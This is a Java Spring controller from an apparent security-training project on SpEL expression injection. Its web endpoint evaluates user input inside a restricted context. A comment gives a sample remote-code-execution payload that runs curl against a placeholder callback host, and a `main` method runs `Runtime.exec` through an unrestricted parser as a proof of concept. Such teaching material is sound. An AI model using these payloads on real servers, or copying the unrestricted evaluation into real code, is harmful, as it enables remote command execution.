package org.joychou.controller;

import org.joychou.util.WebUtils;
import org.springframework.expression.EvaluationContext;
import org.springframework.expression.ExpressionParser;
import org.springframework.expression.TypeLocator;
import org.springframework.expression.spel.SpelEvaluationException;
import org.springframework.expression.spel.SpelMessage;
import org.springframework.expression.spel.standard.SpelExpressionParser;
import org.springframework.expression.spel.support.StandardEvaluationContext;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;

import java.util.ArrayList;


/**
 * SpEL Injection
 *
 * @author JoyChou @2019-01-17
 */
@RestController
public class SpEL {

    /**
     * Build an evaluation context that cannot reach arbitrary code: no type references
     * (T(...) / new X()), no method calls, no constructors and no property accessors.
     * Spring 4.3.6 (Spring Boot 1.5.1) has no SimpleEvaluationContext, so the
     * equivalent restrictions are applied to StandardEvaluationContext.
     */
    private static EvaluationContext restrictedContext() {
        StandardEvaluationContext context = new StandardEvaluationContext();
        context.setTypeLocator(new TypeLocator() {
            @Override
            public Class<?> findType(String typeName) {
                throw new SpelEvaluationException(SpelMessage.TYPE_NOT_FOUND, typeName);
            }
        });
        context.setConstructorResolvers(new ArrayList<org.springframework.expression.ConstructorResolver>());
        context.setMethodResolvers(new ArrayList<org.springframework.expression.MethodResolver>());
        context.setPropertyAccessors(new ArrayList<org.springframework.expression.PropertyAccessor>());
        return context;
    }

    /**
     * SpEL to RCE
     * http://localhost:8080/spel/vul/?expression=xxx.
     * xxx is urlencode(exp)
     * exp: T(java.lang.Runtime).getRuntime().exec("curl xxx.ceye.io")
     */
    @GetMapping("/spel/vuln")
    public String rce(String expression) {
        ExpressionParser parser = new SpelExpressionParser();
        Object value = parser.parseExpression(expression).getValue(restrictedContext());
        return WebUtils.escapeHtml(String.valueOf(value));
    }

    public static void main(String[] args) {
        ExpressionParser parser = new SpelExpressionParser();
        String expression = "T(java.lang.Runtime).getRuntime().exec(\"open -a Calculator\")";
        String result = parser.parseExpression(expression).getValue().toString();
        System.out.println(result);
    }
}
